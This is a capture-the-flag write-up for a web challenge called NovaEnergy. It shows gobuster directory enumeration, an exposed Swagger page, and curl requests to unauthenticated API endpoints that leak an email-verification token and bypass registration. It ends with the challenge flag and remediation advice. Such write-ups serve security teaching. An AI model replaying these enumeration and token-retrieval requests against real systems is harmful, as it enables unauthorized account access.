---
title: "NovaEnergy - Web Exploitation"
description: Exposed Swagger/OpenAPI docs leaking an email verification token via an unauthenticated internal endpoint — Broken Access Control leading to registration bypass
tags: [CTF, Web, HTB]
robots: index, follow
lang: en
break: true
---

# NovaEnergy Write-up

[TOC]

## How it works

Based on the challenge scenario, this web application is an internal file-sharing platform, intended to be used only by employees or administrator accounts.

For security reasons, the application doesn't allow normal self-registration or login. Instead, new accounts must be verified through a token sent to an email address under the hardcoded domain `@gonuclear.com`.

![image](https://hackmd.io/_uploads/S1P0lNYZXg.png)

> [!NOTE]
> This means we can't register or log in as a normal employee, since we don't control any valid `@gonuclear.com` mailbox to receive the verification email.

## The problem

Initially, I look through the page source of the main/register page for any hints or hardcoded secrets.

```html
<!-- Core JavaScript modules -->
<script src="/static/script.js"></script>
<script src="/static/utils.js"></script>
<script src="/static/auth.js"></script>
<script src="/static/api.js"></script>
```

However, I couldn't find any valid information or leaked accounts to abuse here.

### Exploit chain

Next, I try to brute-force/fuzz the web app's endpoints with `gobuster`.

Command:
```bash
┌──(kali㉿kali)-[~/CTF/forensic]
└─$ gobuster dir -u "http://154.57.164.79:36147/" -w /usr/share/dirbuster/wordlists/directory-list-lowercase-2.3-medium.txt 
===============================================================
Gobuster v3.8.2
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://154.57.164.79:36147/
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/dirbuster/wordlists/directory-list-lowercase-2.3-medium.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.8.2
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
login                (Status: 200) [Size: 2915]
register             (Status: 200) [Size: 3224]
static               (Status: 301) [Size: 169] [--> http://154.57.164.79/static/]
upload               (Status: 302) [Size: 199] [--> /login]
api                  (Status: 301) [Size: 169] [--> http://154.57.164.79/api/]
logout               (Status: 200) [Size: 1313]
dashboard            (Status: 302) [Size: 199] [--> /login]
```

Most of these endpoints require a valid, logged-in account to access. One stands out though: `/api` — the app relies heavily on API requests for registration, login, and email verification, so it's worth digging into further.

After some research, I found a sub-path under `/api` worth fuzzing further:

```bash
┌──(kali㉿kali)-[~/CTF/forensic]
└─$ gobuster dir -u "http://154.57.164.79:36147/api/" -w /usr/share/dirbuster/wordlists/directory-list-lowercase-2.3-medium.txt 
===============================================================
Gobuster v3.8.2
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://154.57.164.79:36147/api/
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/dirbuster/wordlists/directory-list-lowercase-2.3-medium.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.8.2
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
login                (Status: 405) [Size: 31]
register             (Status: 405) [Size: 31]
docs                 (Status: 200) [Size: 962]
files                (Status: 401) [Size: 30]
```

> [!WARNING]
> One endpoint returns a clean 200 OK: `http://154.57.164.79:36147/api/docs` — an exposed Swagger/OpenAPI documentation page.

### What's the real vulnerability here?

An exposed Swagger/OpenAPI page is not a vulnerability by itself — but it hands an attacker a full map of every backend route, including internal endpoints that were never meant to be called directly by a client.

That's exactly what happens here: `/api/docs` reveals two POST endpoints under the **GoNuclear Vault System** that should only ever be triggered server-side as part of the registration/verification flow:
- `/api/userDetails` — returns a user's account record, **including their email-verification token**
- `/api/email-verify` — verifies an account given an email + token pair

Neither endpoint enforces any authentication or authorization. The real issue is **Broken Access Control / sensitive data exposure**: a verification token that's supposed to only ever reach the user's real inbox can instead be read back directly from the API by anyone who knows (or registers) the target email address.

![image](https://hackmd.io/_uploads/rkvSWdFbXg.png)

### Attack path

1. Register a new account using the hardcoded `@gonuclear.com` domain, e.g. `hello@gonuclear.com`, with an arbitrary password.
2. The app then requires email verification via a token it generated — a token we were never actually sent. Instead of checking an inbox we don't have, request it directly from `/api/userDetails`:

```bash
┌──(kali㉿kali)-[~/CTF/forensic]
└─$ curl -X 'POST' \
  'http://154.57.164.81:34091/api/userDetails' \
  -H 'accept: application/json' \
  -H 'Content-Type: application/json' \
  -d '{"email": "hello@gonuclear.com"}'
{"id":2,"email":"hello@gonuclear.com","is_verified":false,"created_at":"2026-12-23T16:16:12.198738","verifyToken":"1ee64088-4ca8-4645-8019-6047484db698","last_login":null}
```

*(Note: the target IP/port here differs from the earlier recon step — likely because the challenge instance was redeployed with a new address between sessions. Worth double-checking this is accurate before publishing.)*

This leaks `verifyToken: 1ee64088-4ca8-4645-8019-6047484db698`.

3. Finally, verify the email using `/api/email-verify` with the leaked token:

```bash
┌──(kali㉿kali)-[~/CTF/forensic]
└─$ curl -X 'POST' \
  'http://154.57.164.81:34091/api/email-verify' \
  -H 'accept: application/json' \
  -H 'Content-Type: application/json' \
  -d '{"email": "hello@gonuclear.com","token":"1ee64088-4ca8-4645-8019-6047484db698"}'
{"message":"Email verified successfully"}
```

I can now log in to the website as a normal (verified) user.

## Flag

Once logged in as a normal employee, I can download the file `flag.txt` and retrieve the flag.

---
**FLAG:** `HTB{g00d_j0b_r3g1str4ti0n_byp4s5}`
**Author:** @KKhao
**Solved:** 23/12/2026

## Remediation recommendations

- Never expose internal-only API endpoints (such as `/api/userDetails`) without authentication — these should only be callable from trusted backend services, not public clients.
- Verification tokens must never be retrievable through any API response; they should only ever be delivered via the original side-channel (email, SMS, etc.).
- Restrict or disable public access to Swagger/OpenAPI documentation (`/api/docs`) in production environments, or gate it behind authentication.
- Add rate-limiting and logging/alerting on sensitive endpoints like registration and verification flows to catch abuse early.
